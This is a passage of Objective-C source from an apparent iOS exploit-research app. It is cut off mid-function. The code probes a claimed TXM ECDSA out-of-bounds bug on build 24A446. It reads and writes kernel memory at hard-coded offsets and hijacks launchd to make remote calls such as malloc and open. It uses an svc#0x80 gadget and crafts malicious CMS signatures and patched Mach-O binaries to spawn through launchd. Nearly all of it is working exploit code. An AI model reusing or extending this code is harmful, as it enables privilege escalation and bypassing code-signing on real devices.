    if (idx != 0 || sidTag != 0x30) {
        return [NSString stringWithFormat:@"signerIdx=%ld sidTag=0x%lx (want idx=0 tag=0x30)", (long)idx, (long)sidTag];
    }
    if (outEContent) *outEContent = ec;
    return nil;
}

#pragma mark v4 sequential TXM executor module

@interface KPTXMWindowBugModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPTXMWindowBugModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"root.txm.window_l4_oob";
        _title = @"TXM ECDSA Window L<4 v6.3";
        _subtitle = @"24A446 TXM window L=1 via cs_blob CMS (slot 0x10000) and profile CMS on fresh-inode Mach-O copies; verified launchd fnAdjust gate.";
        _icon = @"exclamationmark.shield.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run (v6.3 fresh-inode matrix)";
    }
    return self;
}

static void KPXT6FlushBuf(NSMutableString *buf) {
    if (buf && buf.length) {
        KPXT4WriteTraceSync(buf);
        [buf setString:@""];
    }
}

- (NSString *)runReport {
    self.lastRunPassed = NO;
    self.statusSummary = @"Running v6.3";
    NSMutableString *report = [NSMutableString string];
    [report setString:[NSString stringWithFormat:@"=== KexProofV6 TXM Bit-Reader L<4 Probe v6.3 marker=%s ===\n", "txm6-v4"]];

    NSString *docsDir = KPXT4DocumentsDir();
    NSString *stagePath = [docsDir stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSString *tracePath = KPXT4TracePath();
    NSString *bootPath = [docsDir stringByAppendingPathComponent:@"txm_boottime.bin"];

    struct timeval btNow = {0};
    size_t btLen = sizeof(btNow);
    sysctlbyname("kern.boottime", &btNow, &btLen, NULL, 0);

    NSData *prevStage = [NSData dataWithContentsOfFile:stagePath];
    NSString *prevStageStr = prevStage ? ([[NSString alloc] initWithData:prevStage encoding:NSUTF8StringEncoding] ?: @"") : @"";
    prevStageStr = [prevStageStr stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    NSData *prevBtData = [NSData dataWithContentsOfFile:bootPath];
    BOOL bootChanged = NO;
    if (prevBtData.length == sizeof(struct timeval)) {
        struct timeval prevBt = {0};
        memcpy(&prevBt, prevBtData.bytes, sizeof(prevBt));
        bootChanged = (prevBt.tv_sec != btNow.tv_sec) || (prevBt.tv_usec != btNow.tv_usec);
    }
    KPXT4WriteSmallSync(bootPath, [NSData dataWithBytes:&btNow length:sizeof(btNow)]);

    KPXT4Out(report, @"Device build=%@ machine=%@ pid=%d bootChanged=%d prevStage=%@",
             KPXT4SysctlStr("kern.osversion"), KPXT4SysctlStr("hw.machine"), getpid(), bootChanged,
             prevStageStr.length ? prevStageStr : @"(none)");
    if (prevStageStr.length) KPXT4Out(report, @"PREV_STAGE: %@", prevStageStr);

    NSString *prevTrace = [NSString stringWithContentsOfFile:tracePath encoding:NSUTF8StringEncoding error:nil];
    if (prevTrace.length) {
        NSArray<NSString *> *lines = [prevTrace componentsSeparatedByString:@"\n"];
        NSUInteger start = lines.count > 90 ? lines.count - 90 : 0;
        NSMutableArray<NSString *> *tail = [NSMutableArray array];
        for (NSUInteger i = start; i < lines.count; i++) {
            if (lines[i].length) [tail addObject:lines[i]];
        }
        NSString *dump = [NSString stringWithFormat:@"=== PREVIOUS TRACE TAIL (%lu lines) ===\n%@", (unsigned long)tail.count, [tail componentsJoinedByString:@"\n"]];
        [report appendFormat:@"%@\n", dump];
        KPXT4WriteTraceSync([NSString stringWithFormat:@"=== ARCHIVED PREV RUN TRACE ===\n%@", prevTrace]);
        NSString *prevSave = [docsDir stringByAppendingPathComponent:@"txm_bug_trace_prev.log"];
        [[NSFileManager defaultManager] removeItemAtPath:prevSave error:nil];
        [[NSFileManager defaultManager] moveItemAtPath:tracePath toPath:prevSave error:nil];
    }
    KPXT4FsyncDir(docsDir);
    KPXT4WriteTraceSync(report);

    NSString *bundlePath = NSBundle.mainBundle.bundlePath;
    NSString *provPath = [bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *origCMS = [NSData dataWithContentsOfFile:provPath];
    NSString *srcExecPath = NSBundle.mainBundle.executablePath;
    NSData *infoData = [NSData dataWithContentsOfFile:[bundlePath stringByAppendingPathComponent:@"Info.plist"]];
    NSData *srcMacho = [NSData dataWithContentsOfFile:srcExecPath];
    NSString *execName = srcExecPath.lastPathComponent ?: @"KexProofV6";

    NSMutableArray<NSData *> *profG = nil;
    NSData *profEContent = nil;
    BOOL profOK = origCMS.length ? KPXTExtractGenuineCertsAndUUID(origCMS, &profG, nil, &profEContent) : NO;
    KPXT4Out(report, @"Sources: machoLen=%lu provLen=%lu profParseOK=%d profCerts=%lu profEContentLen=%lu infoLen=%lu",
             (unsigned long)srcMacho.length, (unsigned long)origCMS.length, profOK,
             (unsigned long)profG.count, (unsigned long)profEContent.length, (unsigned long)infoData.length);
    if (!profOK || !srcMacho.length || !infoData.length) {
        KPXT4Out(report, @"VERDICT: V63_SRC_INVALID");
        self.statusSummary = @"src invalid";
        return report;
    }

    uint32_t csDataOff = 0, csDataSize = 0, csLcOff = 0;
    BOOL locOK = KPXT6LocateMachoCS(srcMacho, &csDataOff, &csDataSize, &csLcOff);
    NSData *origSB = locOK ? [srcMacho subdataWithRange:NSMakeRange(csDataOff, csDataSize)] : nil;
    NSArray<NSNumber *> *sbTypes = nil;
    NSArray<NSData *> *sbBlobs = nil;
    BOOL sbOK = origSB ? KPXT6ParseSuperblob(origSB, &sbTypes, &sbBlobs) : NO;
    NSData *origCSBlobCMS = nil;
    NSData *origCDBlob = nil;
    NSMutableString *sbSummary = [NSMutableString string];
    if (sbOK) {
        for (NSUInteger i = 0; i < sbTypes.count; i++) {
            uint32_t t = [sbTypes[i] unsignedIntValue];
            NSData *bl = sbBlobs[i];
            const uint8_t *bp = (const uint8_t *)bl.bytes;
            uint32_t m = bl.length >= 4 ? KPXT6BE32(bp) : 0;
            [sbSummary appendFormat:@"t=0x%x:m=0x%x:l=%lu ", t, m, (unsigned long)bl.length];
            if (t == 0x10000 && bl.length > 8 && m == 0xfade0b01) origCSBlobCMS = [bl subdataWithRange:NSMakeRange(8, bl.length - 8)];
            if (t == 0) origCDBlob = bl;
        }
    }
    KPXT4Out(report, @"cs_blob: locOK=%d dataOff=%u dataSize=%u sbParseOK=%d origCSCMSLen=%lu CDLen=%lu slots=[%@]",
             locOK, csDataOff, csDataSize, sbOK, (unsigned long)origCSBlobCMS.length, (unsigned long)origCDBlob.length, sbSummary);

    BOOL hasCS = (sbOK && origCSBlobCMS.length > 0 && origCDBlob.length > 0 && csDataSize > 0);
    NSMutableArray<NSData *> *origCSG = nil;
    if (origCSBlobCMS.length) KPXTExtractGenuineCertsAndUUID(origCSBlobCMS, &origCSG, nil, nil);

    NSData *cSafe = KPXTBlob(kXT_CERT_S_SAFE, sizeof(kXT_CERT_S_SAFE));
    NSData *cTrig = KPXTBlob(kXT_CERT_S_TRIG, sizeof(kXT_CERT_S_TRIG));

    NSMutableArray<NSDictionary *> *csVariants = [NSMutableArray array];
    NSArray<NSString *> *csLabels = @[@"cs-sa", @"cs-cd"];
    for (NSUInteger vi = 0; hasCS && vi < csLabels.count; vi++) {
        int zMode = (vi == 0) ? 0 : 1;
        NSString *baseLabel = csLabels[vi];
        for (int t = 0; t < 2; t++) {
            BOOL isTrig = (t == 1);
            NSData *sc = isTrig ? cTrig : cSafe;
            NSData *compact = KPXT6BuildECSignerCMS(origCSBlobCMS, sc, nil, NO, zMode, origCDBlob, isTrig);
            NSData *full = KPXT6BuildECSignerCMS(origCSBlobCMS, sc, nil, YES, zMode, origCDBlob, isTrig);
            NSString *lbl = [NSString stringWithFormat:@"%@-%@", baseLabel, isTrig ? @"TRIG" : @"SAFE"];
            if (!compact || !full) {
                KPXT4Out(report, @"[%@] CMS build FAILED compact=%d full=%d", lbl, compact != nil, full != nil);
                continue;
            }
            NSUInteger expFull = 1 + (origCSG ? origCSG.count : 0);
            NSString *errC = KPXT6SelfCheckECMS(compact, sc, 1, nil);
            NSString *errF = KPXT6SelfCheckECMS(full, sc, expFull, nil);
            if (errC || errF) {
                KPXT4Out(report, @"[%@] self-check failed compact=%@ full=%@", lbl, errC ?: @"ok", errF ?: @"ok");
                continue;
            }
            NSData *rebuiltSB = KPXT6RebuildSuperblobReplacingSlot(origSB, 0x10000, KPXT6MakeBlobWrapper(compact));
            NSData *rebuiltSBFull = KPXT6RebuildSuperblobReplacingSlot(origSB, 0x10000, KPXT6MakeBlobWrapper(full));
            BOOL sbFits = (rebuiltSB.length > 0 && rebuiltSB.length <= csDataSize);
            KPXT4Out(report, @"[%@] built CMS compact=%lu full=%lu sbCompact=%lu sbFull=%lu dataSize=%u fits=%d",
                     lbl, (unsigned long)compact.length, (unsigned long)full.length,
                     (unsigned long)rebuiltSB.length, (unsigned long)rebuiltSBFull.length, csDataSize, sbFits);
            [csVariants addObject:@{
                @"label": lbl, @"trigger": @(isTrig), @"kind": isTrig ? @"TRIG" : @"SAFE",
                @"cms": compact, @"cmsFull": full, @"sb": rebuiltSB ?: [NSData data],
                @"sbFull": rebuiltSBFull ?: [NSData data], @"fits": @(sbFits),
            }];
        }
    }

    NSMutableArray<NSDictionary *> *profVariants = [NSMutableArray array];
    NSArray<NSDictionary *> *profSpecs = @[
        @{@"tag": @"prof-sa", @"z": @0, @"mid": @NO},
        @{@"tag": @"prof-cd", @"z": @1, @"mid": @NO},
        @{@"tag": @"prof-m-sa", @"z": @0, @"mid": @YES},
    ];
    NSData *iCert = KPXTBlob(kXT_CERT_I, sizeof(kXT_CERT_I));
    NSData *mSafe = KPXTBlob(kXT_CERT_M_SAFE, sizeof(kXT_CERT_M_SAFE));
    NSData *mTrig = KPXTBlob(kXT_CERT_M_TRIG, sizeof(kXT_CERT_M_TRIG));
    for (NSDictionary *sp in profSpecs) {
        int zMode = [sp[@"z"] intValue];
        BOOL useM = [sp[@"mid"] boolValue];
        NSString *tag = sp[@"tag"];
        for (int t = 0; t < 2; t++) {
            BOOL isTrig = (t == 1);
            NSData *sc = useM ? (isTrig ? mTrig : mSafe) : (isTrig ? cTrig : cSafe);
            NSArray<NSData *> *mid = useM ? @[iCert] : nil;
            NSData *cms = KPXT6BuildECSignerCMS(origCMS, sc, mid, YES, zMode, profEContent, isTrig);
            NSString *lbl = [NSString stringWithFormat:@"%@-%@", tag, isTrig ? @"TRIG" : @"SAFE"];
            if (!cms) {
                KPXT4Out(report, @"[%@] profile CMS build FAILED", lbl);
                continue;
            }
            NSUInteger expCerts = 1 + mid.count + profG.count;
            NSString *err = KPXT6SelfCheckECMS(cms, sc, expCerts, nil);
            if (err) {
                KPXT4Out(report, @"[%@] profile self-check failed: %@", lbl, err);
                continue;
            }
            KPXT4Out(report, @"[%@] profile CMS OK len=%lu zMode=%d certs=%lu", lbl, (unsigned long)cms.length, zMode, (unsigned long)expCerts);
            [profVariants addObject:@{@"label": lbl, @"trigger": @(isTrig), @"kind": isTrig ? @"TRIG" : @"SAFE", @"cms": cms}];
        }
    }

    // Family A: 2 instant diagnostic fcntl probes on existing executable fd (no file copies/writes)
    KPXT4SetDurableStage(@"v63_familyA_start");
    int afd = open(srcExecPath.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    int aOpenErr = errno;
    if (afd >= 0) {
        if (origSB.length) {
            struct { uint64_t f0; uint64_t ptr; uint64_t size; } fa59 = {0, (uint64_t)(uintptr_t)origSB.bytes, (uint64_t)origSB.length};
            errno = 0;
            int r59 = fcntl(afd, 59, &fa59);
            int e59 = errno;
            KPXT4Out(report, @"[FA probe f59 origSB] ret=%d errno=%d(%s)", r59, e59, strerror(e59));
        }
        if (origSB.length) {
            struct { uint64_t f0; uint64_t off; uint64_t size; } fa61 = {0, (uint64_t)csDataOff, (uint64_t)origSB.length};
            errno = 0;
            int r61 = fcntl(afd, 61, &fa61);
            int e61 = errno;
            KPXT4Out(report, @"[FA probe f61 origSB] ret=%d errno=%d(%s)", r61, e61, strerror(e61));
        }
        close(afd);
    } else {
        KPXT4Out(report, @"[FA probe] open srcExecPath failed errno=%d", aOpenErr);
    }
    KPXT4SetDurableStage(@"v63_familyA_done");

    // KRW bulk + launchd session
    int quiesceSt = krw_transport_quiesce(10000);
    BOOL bulkActive = KPS3BeginBulkSession(report);
    KPXT4Out(report, @"KRW bulk session begin: quiesce=%d bulkActive=%d (marker=%s)", quiesceSt, bulkActive, "txm6-v4");
    @try {
        if (!bulkActive) {
            KPXT4Out(report, @"VERDICT: V63_BULK_KRW_BEGIN_FAIL");
            self.statusSummary = @"Bulk KRW begin fail";
            return report;
        }
        KRWInfo info = krw_info();
        uint64_t slide = info.kernelSlide;
        uint64_t roStart = 0, roEnd = 0;
        KPRead64(KP24A446ROZoneBoundsUnslid + slide, &roStart);
        KPRead64(KP24A446ROZoneBoundsUnslid + 8 + slide, &roEnd);
        KPRSetROZoneBounds(roStart, roEnd);

        uint64_t selfProc = 0, launchdProc = 0, selfTask = 0, launchdTask = 0;
        BOOL procPreflightOK = NO;
        uint32_t lPid = 0;
        for (int attempt = 0; attempt < 3 && !procPreflightOK; attempt++) {
            selfProc = KPFindSelfProc24A446(slide, report);
            selfTask = selfProc ? (selfProc + KP24A446ProcTaskOffset) : 0;
            uint64_t procRO = selfProc ? KPRReadKObjPtr(selfProc + KP24A446ProcROOffset) : 0;
            uint64_t prTask = procRO ? KPRReadKObjPtr(procRO + KP24A446ProcROTaskOffset) : 0;
            launchdProc = KPS3FindProcByPid24A446(1, slide, report);
            launchdTask = launchdProc ? (launchdProc + KP24A446ProcTaskOffset) : 0;
            lPid = 0;
            if (launchdProc) KPRead32(launchdProc + KP24A446ProcPidOffset, &lPid);
            uint64_t lProcRO = launchdProc ? KPRReadKObjPtr(launchdProc + KP24A446ProcROOffset) : 0;
            BOOL lOk = (lProcRO && KPRReadKObjPtr(lProcRO + KP24A446ProcROTaskOffset) == launchdTask);
            procPreflightOK = (launchdProc && lPid == 1 && lOk && selfTask && prTask == selfTask);
            if (!procPreflightOK) usleep(300000);
        }
        KPXT4Out(report, @"proc preflight ok=%d lPid=%u selfTask=0x%llx launchdTask=0x%llx", procPreflightOK, lPid,
                 (unsigned long long)selfTask, (unsigned long long)launchdTask);
        if (!procPreflightOK) {
            KPXT4Out(report, @"VERDICT: V63_PREFLIGHT_PROC_LAYOUT_FAIL");
            self.statusSummary = @"proc preflight fail";
            return report;
        }

        uint64_t localScrSlide = KPRLocalSharedCacheSlide();
        uint32_t selfScr = 0, lScr = 0;
        BOOL haveSelfScr = KPRRead32(selfTask + 0x644, &selfScr);
        BOOL haveLScr = KPRRead32(launchdTask + 0x644, &lScr);
        BOOL fnOk = (haveSelfScr && haveLScr &&
                     (selfScr & 0xfffU) == 0 && (lScr & 0xfffU) == 0 &&
                     selfScr != 0xffffffffU && lScr != 0xffffffffU &&
                     selfScr == (uint32_t)localScrSlide);
        int64_t fnAdjust = fnOk ? ((int64_t)lScr - (int64_t)selfScr) : 0;
        if (fnOk && ((uint64_t)fnAdjust & 0xfffULL) != 0) fnOk = NO;
        KPXT4Out(report, @"fnAdjust strict check: localScrSlide=0x%llx selfScr(0x644)=0x%x lScr(0x644)=0x%x fnAdjust=%lld fnOk=%d",
                 (unsigned long long)localScrSlide, selfScr, lScr, (long long)fnAdjust, fnOk);

        KPRSession ls;
        memset(&ls, 0, sizeof(ls));
        BOOL lsStarted = NO;
        uint64_t lbuf = 0;
        int64_t ldFnAdjust = fnAdjust;
        NSMutableString *srep = [[NSMutableString alloc] init];

        @try {
            NSString *ldVerdict = nil, *ldSummary = nil;
            if (!KPRLaunchdSessionStart(&ls, launchdTask, slide, selfTask, srep, "txm62-ld", &ldVerdict, &ldSummary)) {
                lsStarted = ls.active;
                KPXT6FlushBuf(srep);
                KPXT4Out(report, @"launchd session start failed: %@ %@ — clean stop (no launchd fn called)", ldVerdict, ldSummary);
                KPXT4Out(report, @"VERDICT: V63_LAUNCHD_SESSION_FAIL_SAFE");
                self.statusSummary = @"launchd session fail (clean)";
                return report;
            }
            lsStarted = YES;
            KPXT6FlushBuf(srep);
            KPXT4Out(report, @"launchd session started thread=0x%llx", (unsigned long long)ls.thread);

            if (!fnOk) {
                KPXT4Out(report, @"fnAdjust unverified -> REFUSING any launchd RemoteCall fn jump (launchd left untouched); restoring session");
                KPXT4Out(report, @"VERDICT: V63_FNADJUST_UNVERIFIED_SAFE_STOP");
                self.statusSummary = @"fnAdjust unverified (no jump)";
                return report;
            }

            // Verify getpid/getuid/geteuid before malloc
            uint64_t getpidFn = KPRTargetFn(KPRFnAddr("getpid"), fnAdjust);
            uint64_t getuidFn = KPRTargetFn(KPRFnAddr("getuid"), fnAdjust);
            uint64_t geteuidFn = KPRTargetFn(KPRFnAddr("geteuid"), fnAdjust);
            KPXT4Out(report, @"launchd fn VAs: getpid=0x%llx getuid=0x%llx geteuid=0x%llx malloc=0x%llx",
                     (unsigned long long)getpidFn, (unsigned long long)getuidFn,
                     (unsigned long long)geteuidFn, (unsigned long long)KPRTargetFn(KPRFnAddr("malloc"), fnAdjust));

            uint64_t rPidRaw = 0, rUidRaw = 0, rEuidRaw = 0;
            KPXT4SetDurableStage(@"v63_rc_getpid");
            BOOL pidCall = KPRSessionCall(&ls, getpidFn, NULL, 0, NULL, 0, 6000, &rPidRaw, srep, "v62.getpid");
            KPXT6FlushBuf(srep);
            int32_t rPid = KPRRetInt32(rPidRaw);
            KPXT4Out(report, @"ld.getpid: call=%d r=%d havePending=%d", pidCall, rPid, ls.havePending);

            BOOL rootIdsOK = NO;
            if (pidCall && rPid == 1 && ls.havePending) {
                KPXT4SetDurableStage(@"v63_rc_getuid");
                BOOL uidCall = KPRSessionCall(&ls, getuidFn, NULL, 0, NULL, 0, 6000, &rUidRaw, srep, "v62.getuid");
                KPXT6FlushBuf(srep);
                KPXT4SetDurableStage(@"v63_rc_geteuid");
                BOOL euidCall = uidCall && KPRSessionCall(&ls, geteuidFn, NULL, 0, NULL, 0, 6000, &rEuidRaw, srep, "v62.geteuid");
                KPXT6FlushBuf(srep);
                rootIdsOK = (uidCall && euidCall && KPRRetInt32(rUidRaw) == 0 && KPRRetInt32(rEuidRaw) == 0 && ls.havePending);
                KPXT4Out(report, @"ld.getuid/geteuid: uid=%d euid=%d rootIdsOK=%d pending=%d", KPRRetInt32(rUidRaw), KPRRetInt32(rEuidRaw), rootIdsOK, ls.havePending);
            }
            KPXT4SetDurableStage([NSString stringWithFormat:@"v63_rootids_checked ok=%d", rootIdsOK]);

            if (!rootIdsOK) {
                KPXT4Out(report, @"VERDICT: V63_FNADJUST_GATE_FAILED_NO_MALLOC (launchd pid check did not pass; stopping cleanly)");
                self.statusSummary = @"fnAdjust getpid gate failed (clean)";
                return report;
            }

            uint64_t mallocFn = KPRTargetFn(KPRFnAddr("malloc"), fnAdjust);
            uint64_t ma[1] = { 0x100000 };
            uint64_t lbufRaw = 0;
            KPXT4SetDurableStage(@"v63_rc_malloc");
            BOOL mallocOK = KPRSessionCall(&ls, mallocFn, ma, 1, NULL, 0, 6000, &lbufRaw, srep, "txm62.malloc");
            KPXT6FlushBuf(srep);
            KPXT4Out(report, @"launchd malloc(1MB): ok=%d raw=0x%llx pending=%d", mallocOK, (unsigned long long)lbufRaw, ls.havePending);
            if (!mallocOK || !KPRIsPlausibleUserPtr(lbufRaw)) {
                KPXT4Out(report, @"VERDICT: V63_LAUNCHD_MALLOC_FAIL_CLEAN");
                self.statusSummary = @"launchd malloc fail (clean)";
                return report;
            }
            lbuf = lbufRaw;
            uint64_t setjmpFn = KPRTargetFn(KPRFnAddr("setjmp"), fnAdjust);
            if (!setjmpFn) setjmpFn = KPRTargetFn(KPRFnAddr("_setjmp"), fnAdjust);
            if (!setjmpFn) {
                KPXT4Out(report, @"setjmp fn resolve failed");
                return report;
            }

            uint64_t svcLocal = 0;
            NSArray<NSString *> *candsFn = @[@"getpid", @"getuid", @"close", @"read", @"write", @"unlink", @"mkdir", @"chmod"];
            for (NSString *fnName in candsFn) {
                uint64_t cleanSym = KPRFnAddr(fnName.UTF8String);
                if (!cleanSym) continue;
                uint32_t words[32];
                memcpy(words, (const void *)(uintptr_t)cleanSym, sizeof(words));
                for (int wi = 0; wi < 30; wi++) {
                    if (words[wi] == 0xd4001001 && words[wi + 1] == 0xd65f03c0) {
                        svcLocal = (cleanSym + (uint64_t)(wi * 4)) & 0x7fffffffffULL;
                        break;
                    }
                }
                if (svcLocal) break;
            }
            uint64_t svcLD = svcLocal ? KPRTargetFn(svcLocal, fnAdjust) : 0;
            KPXT4Out(report, @"svc#0x80;ret gadget: local=0x%llx launchd=0x%llx aligned=%d",
                     (unsigned long long)svcLocal, (unsigned long long)svcLD, (svcLD & 3) == 0);

            uint64_t pathAddr = lbuf + 0x8000;
            uint64_t childArgAddr = lbuf + 0x9000;
            KPRPlantString(&ls, setjmpFn, childArgAddr, "--child-probe", srep, "txm62.childarg");
            KPXT6FlushBuf(srep);

            KPXTLd ldCtx;
            memset(&ldCtx, 0, sizeof(ldCtx));
            ldCtx.s = &ls;
            ldCtx.fnAdjust = fnAdjust;
            ldCtx.bufBase = lbuf + 0x20000;
            ldCtx.setjmpFn = setjmpFn;
            ldCtx.openFn = KPXT_LdFn(&ldCtx, "open");
            ldCtx.closeFn = KPXT_LdFn(&ldCtx, "close");
            ldCtx.readFn = KPXT_LdFn(&ldCtx, "read");
            ldCtx.writeFn = KPXT_LdFn(&ldCtx, "write");
            ldCtx.mkdirFn = KPXT_LdFn(&ldCtx, "mkdir");
            ldCtx.chmodFn = KPXT_LdFn(&ldCtx, "chmod");
            ldCtx.killFn = KPXT_LdFn(&ldCtx, "kill");
            ldCtx.accessFn = KPXT_LdFn(&ldCtx, "access");

            NSString *workRoot = [bundlePath stringByAppendingPathComponent:@"txm8_runs"];
            NSMutableString *ioRep = [[NSMutableString alloc] init];
            BOOL mkRoot = KPXT_LdMkdirChmod(&ldCtx, workRoot, 0755, ioRep);
            KPXT4Out(report, @"workRoot mkdir/chmod %@ -> %d", workRoot, mkRoot);
            KPXT6FlushBuf(ioRep);

            // Family B: fcntl(F_ADDSIGS=59) in launchd via svc #0x80, fast sb load via single read() into lbuf memory
            KPXT4Out(report, @"Family B (launchd fcntl) skipped by design: main-binary F_ADDSIGS returns EBADEXEC (0x55) before TXM; going straight to fresh-inode exec matrix");
            if (NO && svcLD && (svcLD & 3) == 0) {
                KPXT4SetDurableStage(@"v63_familyB_start");
                NSMutableArray<NSDictionary *> *fbItems = [NSMutableArray array];
                if (origSB.length) [fbItems addObject:@{@"label": @"base-orig", @"kind": @"BASE", @"sbFull": origSB}];
                for (NSDictionary *cv in csVariants) [fbItems addObject:cv];
                NSString *sbStageLocal = [docsDir stringByAppendingPathComponent:@"txm62_ld_sb.bin"];
                NSUInteger bi = 0, fbDone = 0;
                for (NSDictionary *it in fbItems) {
                    @autoreleasepool {
                        if (!ls.havePending) break;
                        bi++;
                        NSString *lbl = it[@"label"];
                        NSData *sbUse = it[@"sbFull"] ?: it[@"sb"];
                        if (!sbUse.length || sbUse.length > 0x28000) {
                            KPXT4Out(report, @"[FB %@] skip sbLen=%lu", lbl, (unsigned long)sbUse.length);
                            continue;
                        }
                        [sbUse writeToFile:sbStageLocal atomically:YES];
                        NSString *laPath = [workRoot stringByAppendingPathComponent:[NSString stringWithFormat:@"la_%lu.bin", (unsigned long)bi]];
                        KPXT4_LdUnlink(&ldCtx, laPath, ioRep);
                        KPXT4SetDurableStage([NSString stringWithFormat:@"v63_fb_prep idx=%lu label=%@", (unsigned long)bi, lbl]);
                        BOOL copied = KPXT_LdCopyDataFile(&ldCtx, srcExecPath, laPath, srcMacho.length, ioRep);
                        KPXT6FlushBuf(ioRep);

                        // Read sb from local staging file into launchd memory dataSlot via open/read/close RemoteCall
                        uint64_t pp = ldCtx.bufBase + 0x10000;
                        uint64_t dataSlot = ldCtx.bufBase + 0x12000;
                        uint64_t structAddr = lbuf + 0x60000;
                        BOOL loadOK = NO;
                        if (KPRPlantString(&ls, setjmpFn, pp, sbStageLocal.UTF8String, srep, "v62.sbstg.p")) {
                            uint64_t soa[3] = { pp, O_RDONLY, 0 };
                            uint64_t sor = 0;
                            if (KPRSessionCall(&ls, ldCtx.openFn, soa, 3, NULL, 0, 6000, &sor, srep, "v62.sbstg.open")) {
                                int32_t sfd = KPRRetInt32(sor);
                                if (sfd >= 0) {
                                    uint64_t totalR = 0;
                                    while (totalR < sbUse.length) {
                                        uint64_t ra[3] = { (uint64_t)(int64_t)sfd, dataSlot + totalR, (uint64_t)(sbUse.length - totalR) };
                                        uint64_t rr = 0;
                                        if (!KPRSessionCall(&ls, ldCtx.readFn, ra, 3, NULL, 0, 6000, &rr, srep, "v62.sbstg.read")) break;
                                        int64_t nr = (int64_t)(int32_t)KPRRetInt32(rr);
                                        if (nr <= 0) break;
                                        totalR += (size_t)nr;
                                    }
                                    uint64_t sca[1] = { (uint64_t)(int64_t)sfd };
                                    uint64_t scr = 0;
                                    KPRSessionCall(&ls, ldCtx.closeFn, sca, 1, NULL, 0, 5000, &scr, srep, "v62.sbstg.close");
                                    loadOK = (totalR == sbUse.length);
                                }
                            }
                        }
                        KPXT6FlushBuf(srep);

                        uint64_t structVals[3] = { 0, dataSlot, (uint64_t)sbUse.length };
                        BOOL structOK = loadOK && KPRPlantBytes(&ls, setjmpFn, structAddr, structVals, sizeof(structVals), srep, "v62.fb.struct");
                        if (structOK) {
                            KPRPlantString(&ls, setjmpFn, pp, laPath.UTF8String, srep, "v62.fb.path");
                        }
                        uint64_t oa[3] = { pp, (uint64_t)(O_RDWR | O_CLOEXEC), 0 };
                        uint64_t oraw = 0, retX0 = 0, cpsrVal = 0;
                        int32_t lfd = -1;
                        BOOL svcOK = NO;
                        if (structOK && KPRSessionCall(&ls, ldCtx.openFn, oa, 3, NULL, 0, 6000, &oraw, srep, "v62.fb.open")) {
                            lfd = KPRRetInt32(oraw);
                        }
                        KPXT6FlushBuf(srep);

                        KPXT4SetDurableStage([NSString stringWithFormat:@"v63_fb_fcntl label=%@ kind=%@ lfd=%d", lbl, it[@"kind"], lfd]);
                        if (lfd >= 0 && ls.havePending) {
                            uint64_t svcArgs[3] = { (uint64_t)(int64_t)lfd, 59, structAddr };
                            svcOK = KPRSessionCallSvc(&ls, svcLD, 406, svcArgs, 3, 8000, &retX0, &cpsrVal, srep, "v62.fb.f59");
                        }
                        if (lfd >= 0 && ls.havePending) {
                            uint64_t ca[1] = { (uint64_t)(int64_t)lfd };
                            uint64_t cr = 0;
                            KPRSessionCall(&ls, ldCtx.closeFn, ca, 1, NULL, 0, 5000, &cr, srep, "v62.fb.close");
                        }
                        KPXT6FlushBuf(srep);
                        KPXT4_LdUnlink(&ldCtx, laPath, ioRep);
                        fbDone++;
                        BOOL carry = (cpsrVal & 0x20000000) != 0;
                        uint32_t sysErr = carry ? (uint32_t)(retX0 & 0xffffffffULL) : 0;
                        KPXT4Out(report, @"[FB f59 launchd] label=%@ kind=%@ loadOK=%d copied=%d lfd=%d svcOK=%d retX0=0x%llx rawInt=%d carry=%d sysErr=%u cpsr=0x%llx pending=%d",
                                 lbl, it[@"kind"], loadOK, copied, lfd, svcOK, (unsigned long long)retX0,
                                 (int)(int32_t)(retX0 & 0xffffffffULL), carry, sysErr, (unsigned long long)cpsrVal, ls.havePending);
                        KPXT4SetDurableStage([NSString stringWithFormat:@"v63_fb_done label=%@ svcOK=%d sysErr=%u ret=0x%llx", lbl, svcOK, sysErr, (unsigned long long)retX0]);
                        if (!ls.havePending) break;
                    }
                }
                KPXT4Out(report, @"Family B done: %lu launchd fcntl calls completed", (unsigned long)fbDone);
                unlink(sbStageLocal.fileSystemRepresentation);
            } else {
                KPXT4Out(report, @"svc gadget missing or unaligned — skip Family B");
            }

            // Family C: posix_spawn via launchd of FRESH-INODE Mach-O copies (real copy, never hardlink)
            KPXT4SetDurableStage(@"v63_familyC_start");
            NSString *stageExecLocal = [docsDir stringByAppendingPathComponent:@"txm62_stage_exec.bin"];
            NSString *stageProfLocal = [docsDir stringByAppendingPathComponent:@"txm62_stage_prof.bin"];
            NSString *stageInfoLocal = [docsDir stringByAppendingPathComponent:@"txm62_stage_info.plist"];
            [infoData writeToFile:stageInfoLocal atomically:YES];

            NSMutableArray<NSDictionary *> *cRuns = [NSMutableArray array];
            [cRuns addObject:@{@"label": @"c-base-orig", @"kind": @"BASE", @"trigger": @NO, @"execData": srcMacho, @"prov": origCMS}];
            for (NSDictionary *cv in csVariants) {
                BOOL fits = [cv[@"fits"] boolValue];
                NSData *patched = fits ? KPXT6PatchMachoCSRegion(srcMacho, cv[@"sb"], csDataOff, csDataSize, NULL) : nil;
                if (patched) {
                    [cRuns addObject:@{@"label": [@"cscms-" stringByAppendingString:cv[@"label"]], @"kind": cv[@"kind"], @"trigger": cv[@"trigger"],
                                       @"execData": patched, @"prov": origCMS}];
                } else {
                    KPXT4Out(report, @"[%@] skip exec cscms variant (fits=%d sbLen=%lu dataSize=%u)", cv[@"label"], fits,
                             (unsigned long)[cv[@"sb"] length], csDataSize);
                }
            }
            for (NSDictionary *pv in profVariants) {
                [cRuns addObject:@{@"label": pv[@"label"], @"kind": pv[@"kind"], @"trigger": pv[@"trigger"],
                                   @"execData": srcMacho, @"prov": pv[@"cms"]}];
            }
